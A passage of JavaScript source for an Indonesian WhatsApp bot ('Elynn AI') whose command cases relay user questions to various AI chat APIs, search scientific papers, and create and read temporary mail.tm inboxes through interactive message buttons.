          await helpRich.send(jid, { quoted: msg })
          break
        }

        await reactLoading()

        try {
          const result = await askAutoAi(question, {
            apiKey: config.autoAi?.apiKey,
            apiBase: config.autoAi?.apiBase,
            model: config.autoAi?.model || 'gpt-5-mini',
            temperature: config.autoAi?.temperature,
            maxTokens: config.autoAi?.maxTokens,
            timeoutMs: config.autoAi?.timeoutMs,
            fallbackUrl: config.autoAi?.fallbackUrl,
            fallbackTimeoutMs: config.autoAi?.fallbackTimeoutMs
          })

          const rich = new AIRich(sock)
          const providerName = result.fallback
            ? 'Claude • Fallback'
            : String(result.provider || config.autoAi?.model || 'GPT-5 Mini')

          rich.setTitle('🤖 𝗘𝗟𝗬𝗡𝗡 𝗔𝗜')
          rich.setFooter(`${config.botName || 'Elynn AI'} • ${providerName}`)

          const segments = buildRichSegments(String(result.text || ''))

          if (Array.isArray(segments) && segments.length) {
            for (const segment of segments) {
              if (segment.type === 'code') {
                rich.addCode(segment.language || 'plaintext', segment.content)
              } else if (segment.type === 'table') {
                rich.addTable(segment.rows)
              } else if (segment.type === 'text' && segment.content) {
                rich.addText(segment.content)
              }
            }
          } else {
            rich.addText(String(result.text || 'AI tidak memberikan jawaban.'))
          }

          await rich.send(jid, { quoted: msg })
        } catch (err) {
          logError(cmd, err, pushname, sender, jid, body)

          const errorRich = new AIRich(sock)
          errorRich.setTitle('❌ 𝗘𝗟𝗬𝗡𝗡 𝗔𝗜 𝗘𝗥𝗥𝗢𝗥')
          errorRich.setFooter(`${config.botName || 'Elynn AI'} • primary dan fallback gagal`)
          errorRich.addText(apiErrorDetail(err))
          await errorRich.send(jid, { quoted: msg })
        } finally {
          await reactDone()
        }

        break
      }

      //---------------------[ GEMINI PRO / ALWAYS CODEX ] -----------------------\\

      case 'geminipro':
      case 'gemini25':
      case 'gemini-pro': {
        const question = String(text || '').trim()

        if (!question) {
          await reply(
            sock,
            jid,
            `> 🤖 *GEMINI 2.5 PRO*\n> Kirim pertanyaan setelah command.\n\n> Contoh: \`${prefix}geminipro jelaskan event loop JavaScript\``,
            msg
          )
          break
        }

        await reactLoading()

        try {
          const result = await askAlwaysCodexGeminiPro(question)
          const rich = new AIRich(sock)

          rich.setTitle('🤖 𝗚𝗘𝗠𝗜𝗡𝗜 𝟮.𝟱 𝗣𝗥𝗢')
          rich.setFooter(
            `${config.botName || 'Elynn AI'} • ${result.model} • ${result.attribution}`
          )

          const segments = buildRichSegments(result.text)

          if (segments.length) {
            for (const segment of segments) {
              if (segment.type === 'code') {
                rich.addCode(segment.language || 'plaintext', segment.content)
              } else if (segment.type === 'table') {
                rich.addTable(segment.rows)
              } else if (segment.type === 'text' && segment.content) {
                rich.addText(segment.content)
              }
            }
          } else {
            rich.addText(result.text)
          }

          await rich.send(jid, { quoted: msg })
        } catch (err) {
          logError(cmd, err, pushname, sender, jid, body)
          await reply(
            sock,
            jid,
            `> ❌ *GEMINI PRO ERROR*\n> ${apiErrorDetail(err)}`,
            msg
          )
        } finally {
          await reactDone()
        }

        break
      }

      //---------------------[ AIMUSLIM ] -----------------------\\

      case 'aimuslim': {
        if (!text) return reply(sock, jid, '> ⬣ ᴍᴀꜱᴜᴋᴋᴀɴ ᴘᴇʀᴛᴀɴʏᴀᴀɴ ᴀɴᴅᴀ.\n> ⬡ ᴄᴏɴᴛᴏʜ : `.ᴀɪᴍᴜꜱʟɪᴍ ᴀᴘᴀ ɪᴛᴜ ᴘᴜᴀꜱᴀ`', msg)
        try {
          const response = await axios.get(`https://api.cuki.biz.id/api/ai/aimuslim?apikey=${cukiApiKey}&query=${encodeURIComponent(text)}`)
          if (response.data && response.data.statusCode === 200) {
            const rawAnswer = response.data.results
            const headerText = '> 乂 *ᴀɪ — ᴍᴜꜱʟɪᴍ*'
            if (hasRichStructure(rawAnswer)) {
              const rich = new AIRich(sock)
              rich.setTitle(headerText)
              for (const seg of buildRichSegments(rawAnswer)) {
                if (seg.type === 'code') rich.addCode(seg.language, seg.content)
                else if (seg.type === 'table') rich.addTable(seg.rows)
                else if (seg.type === 'text' && seg.content) rich.addText(seg.content)
              }
              await rich.send(jid, { quoted: msg })
            } else {
              const formatted = formatGptReplyAsText(rawAnswer)
              await reply(sock, jid, `${headerText}\n\n${formatted}`, msg)
            }
          } else {
            await sock.sendMessage(jid, { text: `> ❌ @${sender.split('@')[0]} ᴛᴇʀᴊᴀᴅɪ ᴇʀʀᴏʀ, ᴄᴏʙᴀ ʟᴀɢɪ ɴᴀɴᴛɪ.`, mentions: [sender] }, { quoted: msg })
          }
        } catch (err) {
          logError(cmd, err, pushname, sender, jid, body)
          const _errTxt = `> ❌ @${sender.split('@')[0]} ᴇʀʀᴏʀ ꜱᴀᴀᴛ ᴍᴇɴᴊᴀʟᴀɴᴋᴀɴ ᴘᴇʀɪɴᴛᴀʜ \`.${cmd}\`\n> ⬡ ᴘᴇꜱᴀɴ: ${err?.message || 'ᴜɴᴋɴᴏᴡɴ ᴇʀʀᴏʀ'}\n> ⬡ ᴄᴏʙᴀ ʟᴀɢɪ ɴᴀɴᴛɪ.`
          await sock.sendMessage(jid, { text: _errTxt, mentions: [sender] }, { quoted: msg })
        }
        await reactDone()
        break
      }

      //---------------------[ DEEPSEEK ] -----------------------\\

      case 'deepseek': {
        if (!text) return reply(sock, jid, '> ⬣ ᴍᴀꜱᴜᴋᴋᴀɴ ᴘᴇʀᴛᴀɴʏᴀᴀɴ ᴀɴᴅᴀ.\n> ⬡ ᴄᴏɴᴛᴏʜ : `.ᴅᴇᴇᴘꜱᴇᴇᴋ ᴀᴘᴀ ɪᴛᴜ ᴊᴀᴠᴀꜱᴄʀɪᴘᴛ`', msg)
        try {
          const response = await axios.get(`https://api.cuki.biz.id/api/ai/deepseek?apikey=${cukiApiKey}&question=${encodeURIComponent(text)}`)
          if (response.data && response.data.statusCode === 200 && response.data.status) {
            const rawAnswer = response.data.data.response
            const headerText = '> 乂 *ᴅᴇᴇᴘꜱᴇᴇᴋ — ᴀɪ*'
            if (hasRichStructure(rawAnswer)) {
              const rich = new AIRich(sock)
              rich.setTitle(headerText)
              for (const seg of buildRichSegments(rawAnswer)) {
                if (seg.type === 'code') rich.addCode(seg.language, seg.content)
                else if (seg.type === 'table') rich.addTable(seg.rows)
                else if (seg.type === 'text' && seg.content) rich.addText(seg.content)
              }
              await rich.send(jid, { quoted: msg })
            } else {
              const formatted = formatGptReplyAsText(rawAnswer)
              await reply(sock, jid, `${headerText}\n\n${formatted}`, msg)
            }
          } else {
            await sock.sendMessage(jid, { text: `> ❌ @${sender.split('@')[0]} ᴛᴇʀᴊᴀᴅɪ ᴇʀʀᴏʀ, ᴄᴏʙᴀ ʟᴀɢɪ ɴᴀɴᴛɪ.`, mentions: [sender] }, { quoted: msg })
          }
        } catch (err) {
          logError(cmd, err, pushname, sender, jid, body)
          const _errTxt = `> ❌ @${sender.split('@')[0]} ᴇʀʀᴏʀ ꜱᴀᴀᴛ ᴍᴇɴᴊᴀʟᴀɴᴋᴀɴ ᴘᴇʀɪɴᴛᴀʜ \`.${cmd}\`\n> ⬡ ᴘᴇꜱᴀɴ: ${err?.message || 'ᴜɴᴋɴᴏᴡɴ ᴇʀʀᴏʀ'}\n> ⬡ ᴄᴏʙᴀ ʟᴀɢɪ ɴᴀɴᴛɪ.`
          await sock.sendMessage(jid, { text: _errTxt, mentions: [sender] }, { quoted: msg })
        }
        await reactDone()
        break
      }

      //---------------------[ EPLISON / SCIPAPER ] -----------------------\\

      case 'eplison':
      case 'scipaper': {
        if (!text) return reply(sock, jid, '> ⬣ ᴍᴀꜱᴜᴋᴋᴀɴ ǫᴜᴇʀʏ ᴊᴜᴅᴜʟ ᴊᴜʀɴᴀʟ / ᴘᴀᴘᴇʀ.\n> ⬡ ᴄᴏɴᴛᴏʜ : `.ᴇᴘʟɪꜱᴏɴ ᴍᴀᴄʜɪɴᴇ ʟᴇᴀʀɴɪɴɢ`', msg)
        try {
          const response = await axios.get(`https://api.cuki.biz.id/api/search/eplison?apikey=${cukiApiKey}&question=${encodeURIComponent(text)}`)
          if (response.data && response.data.statusCode === 200 && response.data.status) {
            const papers = response.data.data.papers || []
            if (papers.length === 0) {
              return reply(sock, jid, `> ⬣ ᴘᴀᴘᴇʀ ᴛɪᴅᴀᴋ ᴅɪᴛᴇᴍᴜᴋᴀɴ ᴜɴᴛᴜᴋ ǫᴜᴇʀʏ: \`${text}\``, msg)
            }
            let paperText = `> 乂 *ᴇᴘʟɪꜱᴏɴ\n> ʜᴀꜱɪʟ ᴘᴇ ᴘᴇɴᴄᴀʀɪᴀɴ ᴊᴜʀɴᴀʟ ɪʟᴍɪᴀʜ\n\n`
            papers.slice(0, 5).forEach((p, i) => {
              paperText += `╭─[ ✦ *ᴘᴀᴘᴇʀ ${i + 1}* ]\n`
              paperText += `│ ⬡ ᴊᴜᴅᴜʟ : ${p.title}\n`
              paperText += `│ ⬡ ᴘᴇɴᴜʟɪꜱ : ${p.authors}\n`
              paperText += `│ ⬡ ᴛᴀʜᴜɴ : \`${p.year || '-'}\` | 📥 ᴄɪᴛᴇ: \`${p.citationCount || 0}\`\n`
              paperText += `│ ⬡ ᴜʀʟ : ${p.url}\n`
              if (p.abstract && p.abstract !== 'No abstract available' && p.abstract !== '.') {
                const trm = p.abstract.length > 200 ? p.abstract.slice(0, 200) + '...' : p.abstract
                paperText += `│ ⬡ *ᴀʙꜱᴛʀᴀᴋ* :\n│   ${trm.split('\n').join('\n│   ')}\n`
              }
              paperText += `╰─⬣\n\n`
            })
            await reply(sock, jid, paperText.trim(), msg)
          } else {
            await sock.sendMessage(jid, { text: `> ❌ @${sender.split('@')[0]} ᴛᴇʀᴊᴀᴅɪ ᴇʀʀᴏʀ, ᴄᴏʙᴀ ʟᴀɢɪ ɴᴀɴᴛɪ.`, mentions: [sender] }, { quoted: msg })
          }
        } catch (err) {
          logError(cmd, err, pushname, sender, jid, body)
          const _errTxt = `> ❌ @${sender.split('@')[0]} ᴇʀʀᴏʀ ꜱᴀᴀᴛ ᴍᴇɴᴊᴀʟᴀɴᴋᴀɴ ᴘᴇʀɪɴᴛᴀʜ \`.${cmd}\`\n> ⬡ ᴘᴇꜱᴀɴ: ${err?.message || 'ᴜɴᴋɴᴏᴡɴ ᴇʀʀᴏʀ'}\n> ⬡ ᴄᴏʙᴀ ʟᴀɢɪ ɴᴀɴᴛɪ.`
          await sock.sendMessage(jid, { text: _errTxt, mentions: [sender] }, { quoted: msg })
        }
        await reactDone()
        break
      }

            //---------------------[ GITA ] -----------------------\\

            case 'gita': {
        if (!text) return reply(sock, jid, '> ⬣ ᴍᴀꜱᴜᴋᴋᴀɴ ᴘᴇʀᴛᴀɴʏᴀᴀɴ ᴀɴᴅᴀ.\n> ⬡ ᴄᴏɴᴛᴏʜ : `.ɢɪᴛᴀ ᴘᴇʀᴋᴇɴᴀʟᴋᴀɴ ᴅɪʀɪᴍᴜ`', msg)
        try {
          const response = await axios.get(`https://api.cuki.biz.id/api/ai/gita?apikey=${cukiApiKey}&q=${encodeURIComponent(text)}`)
          if (response.data && response.data.statusCode === 200) {
            const rawAnswer = response.data.results
            const headerText = '> 乂 *ʙʜᴀɢᴀᴠᴀᴅ ɢɪᴛᴀ — ᴀɪ*'
            if (hasRichStructure(rawAnswer)) {
              const rich = new AIRich(sock)
              rich.setTitle(headerText)
              for (const seg of buildRichSegments(rawAnswer)) {
                if (seg.type === 'code') rich.addCode(seg.language, seg.content)
                else if (seg.type === 'table') rich.addTable(seg.rows)
                else if (seg.type === 'text' && seg.content) rich.addText(seg.content)
              }
              await rich.send(jid, { quoted: msg })
            } else {
              const formatted = formatGptReplyAsText(rawAnswer)
              await reply(sock, jid, `${headerText}\n\n${formatted}`, msg)
            }
          } else {
            await sock.sendMessage(jid, { text: `> ❌ @${sender.split('@')[0]} ᴛᴇʀᴊᴀᴅɪ ᴇʀʀᴏʀ, ᴄᴏʙᴀ ʟᴀɢɪ ɴᴀɴᴛɪ.`, mentions: [sender] }, { quoted: msg })
          }
        } catch (err) {
          logError(cmd, err, pushname, sender, jid, body)
          const _errTxt = `> ❌ @${sender.split('@')[0]} ᴇʀʀᴏʀ ꜱᴀᴀᴛ ᴍᴇɴᴊᴀʟᴀɴᴋᴀɴ ᴘᴇʀɪɴᴛᴀʜ \`.${cmd}\`\n> ⬡ ᴘᴇꜱᴀɴ: ${err?.message || 'ᴜɴᴋɴᴏᴡɴ ᴇʀʀᴏʀ'}\n> ⬡ ᴄᴏʙᴀ ʟᴀɢɪ ɴᴀɴᴛɪ.`
          await sock.sendMessage(jid, { text: _errTxt, mentions: [sender] }, { quoted: msg })
        }
        await reactDone()
        break
      }

      //---------------------[ NAYA ] -----------------------\\

      case 'naya': {
        if (!text) return reply(sock, jid, '> ⬣ ᴍᴀꜱᴜᴋᴋᴀɴ ᴘᴇʀᴛᴀɴʏᴀᴀɴ ᴀɴᴅᴀ.\n> ⬡ ᴄᴏɴᴛᴏʜ : `.ɴᴀʏᴀ ʜᴀʟᴏ ɴᴀʏ`', msg)
        try {
          const response = await axios.get(`https://api.cuki.biz.id/api/ai/naya?apikey=${cukiApiKey}&question=${encodeURIComponent(text)}`)
          if (response.data && response.data.statusCode === 200 && response.data.status) {
            const rawAnswer = response.data.data.response
            const headerText = '> 乂 *ɴᴀʏᴀ — ᴀɪ*'
            if (hasRichStructure(rawAnswer)) {
              const rich = new AIRich(sock)
              rich.setTitle(headerText)
              for (const seg of buildRichSegments(rawAnswer)) {
                if (seg.type === 'code') rich.addCode(seg.language, seg.content)
                else if (seg.type === 'table') rich.addTable(seg.rows)
                else if (seg.type === 'text' && seg.content) rich.addText(seg.content)
              }
              await rich.send(jid, { quoted: msg })
            } else {
              const formatted = formatGptReplyAsText(rawAnswer)
              await reply(sock, jid, `${headerText}\n\n${formatted}`, msg)
            }
          } else {
            await sock.sendMessage(jid, { text: `> ❌ @${sender.split('@')[0]} ᴛᴇʀᴊᴀᴅɪ ᴇʀʀᴏʀ, ᴄᴏʙᴀ ʟᴀɢɪ ɴᴀɴᴛɪ.`, mentions: [sender] }, { quoted: msg })
          }
        } catch (err) {
          logError(cmd, err, pushname, sender, jid, body)
          const _errTxt = `> ❌ @${sender.split('@')[0]} ᴇʀʀᴏʀ ꜱᴀᴀᴛ ᴍᴇɴᴊᴀʟᴀɴᴋᴀɴ ᴘᴇʀɪɴᴛᴀʜ \`.${cmd}\`\n> ⬡ ᴘᴇꜱᴀɴ: ${err?.message || 'ᴜɴᴋɴᴏᴡɴ ᴇʀʀᴏʀ'}\n> ⬡ ᴄᴏʙᴀ ʟᴀɢɪ ɴᴀɴᴛɪ.`
          await sock.sendMessage(jid, { text: _errTxt, mentions: [sender] }, { quoted: msg })
        }
        await reactDone()
        break
      }

      //---------------------[ NOTEGPT ] -----------------------\\

      case 'notegpt': {
        if (!text) return reply(sock, jid, '> ⬣ ᴍᴀꜱᴜᴋᴋᴀɴ ᴘᴇʀᴛᴀɴʏᴀᴀɴ ᴀɴᴅᴀ.\n> ⬡ ᴄᴏɴᴛᴏʜ : `.ɴᴏᴛᴇɢᴘᴛ ᴀᴘᴀ ɪᴛᴜ ɪɴꜱᴛʀᴜᴍᴇɴᴛ`', msg)
        try {
          const response = await axios.get(`https://api.cuki.biz.id/api/ai/notegpt?apikey=${cukiApiKey}&query=${encodeURIComponent(text)}`)
          if (response.data && response.data.statusCode === 200) {
            const rawAnswer = response.data.results.answer
            const headerText = '> 乂 *ɴᴏᴛᴇ — ɢᴘᴛ*'
            if (hasRichStructure(rawAnswer)) {
              const rich = new AIRich(sock)
              rich.setTitle(headerText)
              for (const seg of buildRichSegments(rawAnswer)) {
                if (seg.type === 'code') rich.addCode(seg.language, seg.content)
                else if (seg.type === 'table') rich.addTable(seg.rows)
                else if (seg.type === 'text' && seg.content) rich.addText(seg.content)
              }
              await rich.send(jid, { quoted: msg })
            } else {
              const formatted = formatGptReplyAsText(rawAnswer)
              await reply(sock, jid, `${headerText}\n\n${formatted}`, msg)
            }
          } else {
            await sock.sendMessage(jid, { text: `> ❌ @${sender.split('@')[0]} ᴛᴇʀᴊᴀᴅɪ ᴇʀʀᴏʀ, ᴄᴏʙᴀ ʟᴀɢɪ ɴᴀɴᴛɪ.`, mentions: [sender] }, { quoted: msg })
          }
        } catch (err) {
          logError(cmd, err, pushname, sender, jid, body)
          const _errTxt = `> ❌ @${sender.split('@')[0]} ᴇʀʀᴏʀ ꜱᴀᴀᴛ ᴍᴇɴᴊᴀʟᴀɴᴋᴀɴ ᴘᴇʀɪɴᴛᴀʜ \`.${cmd}\`\n> ⬡ ᴘᴇꜱᴀɴ: ${err?.message || 'ᴜɴᴋɴᴏᴡɴ ᴇʀʀᴏʀ'}\n> ⬡ ᴄᴏʙᴀ ʟᴀɢɪ ɴᴀɴᴛɪ.`
          await sock.sendMessage(jid, { text: _errTxt, mentions: [sender] }, { quoted: msg })
        }
        await reactDone()
        break
      }

      //---------------------[ POWERBRAIN ] -----------------------\\

      case 'powerbrain': {
        if (!text) return reply(sock, jid, '> ⬣ ᴍᴀꜱᴜᴋᴋᴀɴ ᴘᴇʀᴛᴀɴʏᴀᴀɴ ᴀɴᴅᴀ.\n> ⬡ ᴄᴏɴᴛᴏʜ : `.ᴘᴏᴡᴇʀʙʀᴀɪɴ ᴀᴘᴀ ɪᴛᴜ ᴘᴜᴀꜱᴀ`', msg)
        try {
          const response = await axios.get(`https://api.cuki.biz.id/api/ai/powerbrain?apikey=${cukiApiKey}&query=${encodeURIComponent(text)}`)
          if (response.data && response.data.statusCode === 200) {
            const rawAnswer = response.data.results
            const headerText = '> 乂 *ᴘᴏᴡᴇʀ — ʙʀᴀɪɴ*'
            if (hasRichStructure(rawAnswer)) {
              const rich = new AIRich(sock)
              rich.setTitle(headerText)
              for (const seg of buildRichSegments(rawAnswer)) {
                if (seg.type === 'code') rich.addCode(seg.language, seg.content)
                else if (seg.type === 'table') rich.addTable(seg.rows)
                else if (seg.type === 'text' && seg.content) rich.addText(seg.content)
              }
              await rich.send(jid, { quoted: msg })
            } else {
              const formatted = formatGptReplyAsText(rawAnswer)
              await reply(sock, jid, `${headerText}\n\n${formatted}`, msg)
            }
          } else {
            await sock.sendMessage(jid, { text: `> ❌ @${sender.split('@')[0]} ᴛᴇʀᴊᴀᴅɪ ᴇʀʀᴏʀ, ᴄᴏʙᴀ ʟᴀɢɪ ɴᴀɴᴛɪ.`, mentions: [sender] }, { quoted: msg })
          }
        } catch (err) {
          logError(cmd, err, pushname, sender, jid, body)
          const _errTxt = `> ❌ @${sender.split('@')[0]} ᴇʀʀᴏʀ ꜱᴀᴀᴛ ᴍᴇɴᴊᴀʟᴀɴᴋᴀɴ ᴘᴇʀɪɴᴛᴀʜ \`.${cmd}\`\n> ⬡ ᴘᴇꜱᴀɴ: ${err?.message || 'ᴜɴᴋɴᴏᴡɴ ᴇʀʀᴏʀ'}\n> ⬡ ᴄᴏʙᴀ ʟᴀɢɪ ɴᴀɴᴛɪ.`
          await sock.sendMessage(jid, { text: _errTxt, mentions: [sender] }, { quoted: msg })
        }
        await reactDone()
        break
      }

      //---------------------[ TEMPMAIL / CREATEMAIL ] -----------------------\\

      case 'tempmail':
      case 'createmail': {
        try {
          const responDomainTempmail = await axios.get('https://api.mail.tm/domains')
          const domainTempmail = responDomainTempmail.data['hydra:member']?.[0]?.domain
          if (!domainTempmail) return reply(sock, jid, '> ⬣ ɢᴀɢᴀʟ ᴍᴇɴɢᴀᴍʙɪʟ ᴅᴏᴍᴀɪɴ ᴛᴇᴍᴘᴍᴀɪʟ.', msg)
          const usernameTempmail = `elynn${Date.now()}${Math.floor(Math.random() * 1000)}`
          const alamatAkunTempmail = `${usernameTempmail}@${domainTempmail}`
          const passwordAkunTempmail = `Pwd${Math.random().toString(36).slice(2)}!`
          await axios.post('https://api.mail.tm/accounts', { address: alamatAkunTempmail, password: passwordAkunTempmail })
          const pengirimPesanTempmail = msg.key.participant || msg.key.remoteJid
          tempMailStore.set(pengirimPesanTempmail, { address: alamatAkunTempmail, password: passwordAkunTempmail })
          let teksInformasiTempmail = `> 乂 *𝗧𝗘𝗠𝗣𝗢𝗥𝗔𝗥𝗬 𝗠𝗔𝗜𝗟*\n\n`
          teksInformasiTempmail += `╭─[ ✦ *ɪɴꜰᴏʀᴍᴀꜱɪ ᴀᴋᴜɴ* ]\n`
          teksInformasiTempmail += `│ ⬡ ᴇᴍᴀɪʟ : \`${alamatAkunTempmail}\`\n`
          teksInformasiTempmail += `│ ⬡ ᴘᴀꜱꜱᴡᴏʀᴅ : \`${passwordAkunTempmail}\`\n`
          teksInformasiTempmail += `╰─⬣\n\n`
          teksInformasiTempmail += `> ⬡ ɢᴜɴᴀᴋᴀɴ ᴛᴏᴍʙᴏʟ ᴅɪ ʙᴀᴡᴀʜ ᴜɴᴛᴜᴋ ᴍᴇɴʏᴀʟɪɴ ᴇᴍᴀɪʟ ᴀᴛᴀᴜ ᴍᴇɴɢᴇᴄᴇᴋ ᴋᴏᴛᴀᴋ ᴍᴀꜱᴜᴋ.`
          const pesanInteraktifTempmail = {
            body: { text: teksInformasiTempmail.trim() },
            footer: { text: `✦ ᴛᴇᴍᴘᴍᴀɪʟ ɢᴇɴᴇʀᴀᴛᴏʀ sʏsᴛᴇᴍ` },
            contextInfo: {
              isForwarded: true,
              forwardingScore: 9999999,
              forwardedNewsletterMessageInfo: {
                newsletterJid: config.channelId,
                newsletterName: config.channelName,
                serverMessageId: 143
              }
            },
            nativeFlowMessage: {
              buttons: [
                {
                  name: 'quick_reply',
                  buttonParamsJson: JSON.stringify({
                    display_text: `📥 ᴄᴇᴋ ɪɴʙᴏx ᴇᴍᴀɪʟ`,
                    id: `${config.prefix}cekmail`
                  })
                },
                {
                  name: 'cta_copy',
                  buttonParamsJson: JSON.stringify({
                    display_text: `📋 ᴄᴏᴘʏ ᴀʟᴀᴍᴀᴛ ᴇᴍᴀɪʟ`,
                    id: "copy_alamat_tempmail",
                    copy_code: alamatAkunTempmail
                  })
                }
              ]
            }
          }
          const pesanKirimTempmail = generateWAMessageFromContent(jid, {
            viewOnceMessage: {
              message: {
                messageContextInfo: { deviceListMetadata: {}, deviceListMetadataVersion: 2 },
                interactiveMessage: pesanInteraktifTempmail
              }
            }
          }, { quoted: msg, userJid: sock.user.jid })
          await sock.relayMessage(jid, pesanKirimTempmail.message, { messageId: pesanKirimTempmail.key.id })
        } catch (errorTempmailSystem) {
          console.error(errorTempmailSystem)
          await sock.sendMessage(jid, { text: `> ❌ @${sender.split('@')[0]} ᴛᴇʀᴊᴀᴅɪ ᴇʀʀᴏʀ, ᴄᴏʙᴀ ʟᴀɢɪ ɴᴀɴᴛɪ.`, mentions: [sender] }, { quoted: msg })
        }
        await reactDone()
        break
      }

      //---------------------[ CEKMAIL / INBOXMAIL ] -----------------------\\

      case 'cekmail':
      case 'inboxmail': {
        try {
          const pengirimPesanCekmail = msg.key.participant || msg.key.remoteJid
          const dataAkunCekmail = tempMailStore.get(pengirimPesanCekmail)
          if (!dataAkunCekmail) return reply(sock, jid, '> ⬣ ʟᴜ ʙᴇʟᴜᴍ ᴘᴜɴʏᴀ ᴛᴇᴍᴘᴍᴀɪʟ, ʙᴜᴀᴛ ᴅᴜʟᴜ ᴘᴀᴋᴀɪ : `.tempmail`', msg)
          const responTokenCekmail = await axios.post('https://api.mail.tm/token', {
            address: dataAkunCekmail.address,
            password: dataAkunCekmail.password
          })
          const aksesTokenCekmail = responTokenCekmail.data.token
          const responDaftarPesanCekmail = await axios.get('https://api.mail.tm/messages', {
            headers: { Authorization: `Bearer ${aksesTokenCekmail}` }
          })
          const arrayPesanCekmail = responDaftarPesanCekmail.data['hydra:member'] || []
          if (arrayPesanCekmail.length === 0) {
            const pesanInteraktifKosongCekmail = {
              body: { text: `> 乂 *𝗜𝗡𝗕𝗢𝗫 𝗧𝗘𝗠𝗣 𝗠𝗔𝗜𝗟*\n> ⬡ ᴇᴍᴀɪʟ : \`${dataAkunCekmail.address}\`\n\n> ⬣ ʙᴇʟᴜᴍ ᴀᴅᴀ ᴘᴇꜱᴀɴ ᴍᴀꜱᴜᴋ ꜱᴀᴀᴛ ɪɴɪ, ᴄᴏʙᴀ ᴛᴜɴɢɢᴜ ʙᴇʙᴇʀᴀᴘᴀ ꜱᴀᴀᴛ ʟᴀɢɪ.` },
              footer: { text: `✦ ᴛᴇᴍᴘᴍᴀɪʟ ɪɴʙᴏx sʏsᴛᴇᴍ` },
              contextInfo: {
                isForwarded: true,
                forwardingScore: 9999999,
                forwardedNewsletterMessageInfo: {
                  newsletterJid: config.channelId,
                  newsletterName: config.channelName,
                  serverMessageId: 143
                }
              },
              nativeFlowMessage: {
                buttons: [
                  {
                    name: 'quick_reply',
                    buttonParamsJson: JSON.stringify({
                      display_text: `🔄 ʀᴇꜰʀᴇꜱʜ ɪɴʙᴏx ꜱᴇᴋᴀʀᴀɴɢ`,
                      id: `${config.prefix}cekmail`
                    })
                  }
                ]
              }
            }
            const pesanKirimKosongCekmail = generateWAMessageFromContent(jid, {
              viewOnceMessage: {
                message: {
                  messageContextInfo: { deviceListMetadata: {}, deviceListMetadataVersion: 2 },
                  interactiveMessage: pesanInteraktifKosongCekmail
                }
              }
            }, { quoted: msg, userJid: sock.user.jid })
            return await sock.relayMessage(jid, pesanKirimKosongCekmail.message, { messageId: pesanKirimKosongCekmail.key.id })
          }
          let teksInformasiInboxCekmail = `> 乂 *𝗜𝗡𝗕𝗢𝗫 𝗧𝗘𝗠𝗣 𝗠𝗔𝗜𝗟*\n\n`
          teksInformasiInboxCekmail += `╭─[ ✦ *ɪɴꜰᴏʀᴍᴀꜱɪ ᴀᴋᴜɴ* ]\n`
          teksInformasiInboxCekmail += `│ ⬡ ᴇᴍᴀɪʟ : \`${dataAkunCekmail.address}\`\n`
          teksInformasiInboxCekmail += `│ ⬡ ᴛᴏᴛᴀʟ ᴘᴇꜱᴀɴ : \`${arrayPesanCekmail.length} ᴘᴇꜱᴀɴ\`\n`
          teksInformasiInboxCekmail += `╰─⬣\n\n`
          teksInformasiInboxCekmail += `> ⬡ ꜱɪʟᴀᴋᴀɴ ᴘɪʟɪʜ ᴘᴇꜱᴀɴ ʏᴀɴɢ ɪɴɢɪɴ ᴅɪʙᴀᴄᴀ ᴍᴇʟᴀʟᴜɪ ᴛᴏᴍʙᴏʟ ᴅɪ ʙᴀᴡᴀʜ ɪɴɪ.`
          const barisPilihanPesanCekmail = arrayPesanCekmail.slice(0, 10).map((dataPesanSatuanCekmail) => ({
            title: `📩 ${dataPesanSatuanCekmail.subject ? dataPesanSatuanCekmail.subject.slice(0, 50) : '(𝘁𝗮𝗻𝗽𝗮 𝘀𝘂𝗯𝗷𝗲𝗸)'}`,
            id: `${config.prefix}bacamail ${dataPesanSatuanCekmail.id}`,
            description: `𝗱𝗮𝗿𝗶: ${dataPesanSatuanCekmail.from?.address || '𝘂𝗻𝗸𝗻𝗼𝘄𝗻'}`
          }))
          const pesanInteraktifIsiCekmail = {
            body: { text: teksInformasiInboxCekmail.trim() },
            footer: { text: `✦ ᴛᴇᴍᴘᴍᴀɪʟ ɪɴʙᴏx sʏsᴛᴇᴍ` },
            contextInfo: {
              isForwarded: true,
              forwardingScore: 9999999,
              forwardedNewsletterMessageInfo: {
                newsletterJid: config.channelId,
                newsletterName: config.channelName,
                serverMessageId: 143
              }
            },
            nativeFlowMessage: {
              messageParamsJson: JSON.stringify({
                bottom_sheet: {
                  in_thread_buttons_limit: 2,
                  divider_indices: [],
                  list_title: '乂 𝗗𝗔𝗙𝗧𝗔𝗥 𝗣𝗘𝗦𝗔𝗡 𝗠𝗔𝗦𝗨𝗞',
                  button_title: '📩 𝗣𝗜𝗟𝗜𝗛 𝗣𝗘𝗦𝗔𝗡'
                }
              }),
              buttons: [
                {
                  name: 'single_select',
                  buttonParamsJson: JSON.stringify({
                    title: '📩 𝗣𝗜𝗟𝗜𝗛 𝗣𝗘𝗦𝗔𝗡',
                    sections: [
                      {
                        title: '✦ 𝗽𝗲𝘀𝗮𝗻 𝗺𝗮𝘀𝘂𝗸 𝘁𝗲𝗿𝗯𝗮𝗿𝘂',
                        highlight_label: 'ʙᴀᴄᴀ ᴘᴇꜱᴀɴ',
                        rows: barisPilihanPesanCekmail
                      }
                    ]
                  })
                },
                {
                  name: 'quick_reply',
                  buttonParamsJson: JSON.stringify({
                    display_text: `🔄 ʀᴇꜰʀᴇꜱʜ ɪɴʙᴏx ʟᴀɢɪ`,
                    id: `${config.prefix}cekmail`
                  })
                }
              ]
            }
          }
          const pesanKirimIsiCekmail = generateWAMessageFromContent(jid, {
            viewOnceMessage: {
              message: {
                messageContextInfo: { deviceListMetadata: {}, deviceListMetadataVersion: 2 },
                interactiveMessage: pesanInteraktifIsiCekmail
              }
            }
          }, { quoted: msg, userJid: sock.user.jid })
          await sock.relayMessage(jid, pesanKirimIsiCekmail.message, { messageId: pesanKirimIsiCekmail.key.id })
        } catch (errorCekmailSystem) {
          console.error(errorCekmailSystem)
          await sock.sendMessage(jid, { text: `> ❌ @${sender.split('@')[0]} ᴛᴇʀᴊᴀᴅɪ ᴇʀʀᴏʀ, ᴄᴏʙᴀ ʟᴀɢɪ ɴᴀɴᴛɪ.`, mentions: [sender] }, { quoted: msg })
        }
        await reactDone()
        break
      }

      //---------------------[ BACAMAIL / READMAIL ] -----------------------\\

      case 'bacamail':
      case 'readmail': {
        if (!text) return reply(sock, jid, '> ⬣ ᴍᴀꜱᴜᴋᴋᴀɴ ɪᴅ ᴘᴇꜱᴀɴ ᴀᴛᴀᴜ ɢᴜɴᴀᴋᴀɴ ᴛᴏᴍʙᴏʟ ᴅᴀʀɪ ɪɴʙᴏx.', msg)
